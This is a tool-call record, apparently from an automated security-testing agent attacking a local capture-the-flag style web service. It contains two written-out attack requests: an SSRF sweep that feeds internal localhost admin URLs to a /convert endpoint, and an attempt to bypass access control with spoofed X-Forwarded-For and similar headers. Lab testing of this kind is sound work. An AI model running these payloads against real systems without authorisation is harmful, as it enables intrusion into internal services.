# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssrf_internal_port_sweep","params":{"concurrent":8,"form":{"url":"{{params(u)}}"},"fuzztag":true,"max-body-size":2048,"max-requests":8,"method":"POST","regexp-match":"Error fetching|admin|flag|\u003ch1\u003e","timeout":15,"url":"http://127.0.0.1:32942/convert","variables":{"u":["http://127.0.0.1/admin","http://127.0.0.1:80/admin","http://127.0.0.1:5000/admin","http://127.0.0.1:8000/admin","http://127.0.0.1:8080/admin","http://localhost/admin","http://localhost:32942/admin","http://127.0.0.1:3000/admin"]}},"reason":"SSRF 扫描内部监听端口以定位 admin 服务实际监听端口","tool_name":"do_http_request"},{"identifier":"xff_header_bypass","params":{"headers":{"Forwarded":"for=127.0.0.1","X-Client-IP":"127.0.0.1","X-Forwarded-For":"127.0.0.1","X-Forwarded-Host":"127.0.0.1","X-Originating-IP":"127.0.0.1","X-Real-IP":"127.0.0.1","X-Remote-Addr":"127.0.0.1"},"method":"GET","save-packet":true,"timeout":15,"url":"http://127.0.0.1:32942/admin"},"reason":"测试基于 X-Forwarded-For 等代理头部判定 localhost 的绕过","tool_name":"do_http_request"}],"identifier":"bypass_attempts_ssrf_and_headers"}
```

